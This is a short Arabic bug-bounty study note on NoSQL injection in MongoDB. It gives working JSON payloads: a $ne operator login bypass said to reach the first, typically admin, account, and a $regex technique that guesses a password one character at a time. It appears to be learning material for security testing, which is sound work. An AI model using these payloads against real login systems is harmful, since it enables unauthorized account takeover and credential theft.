> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/02-sql-and-nosql-injection/README|📁 02-sql-and-nosql-injection]]

---

# 🍃 حقن قواعد NoSQL ومشغلات JSON في MongoDB (NoSQL Injection)

> **المرحلة**: 07.2 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $6,000

---

## ⚡ تجاوز شاشة تسجيل الدخول في MongoDB
في طلب الدخول بصيغة JSON:
```json
{
  "username": {"$ne": "invalid_user"},
  "password": {"$ne": "invalid_pass"}
}
```
المعامل `$ne` يعني (Not Equal). هذا يجعل الشرط: "أدخل إذا كان اسم المستخدم لا يساوي قيمة خاطئة وكلمة السر لا تساوي قيمة خاطئة" -> يدخلك على أول حساب في قاعدة البيانات (حساب المسؤول)!

---

## ⚡ تخمين كلمة السر عبر `$regex`:
```json
{
  "username": "admin",
  "password": {"$regex": "^a.*"}
}
```
إذا عاد بـ `200 OK`، فأول حرف من كلمة السر هو `a`!
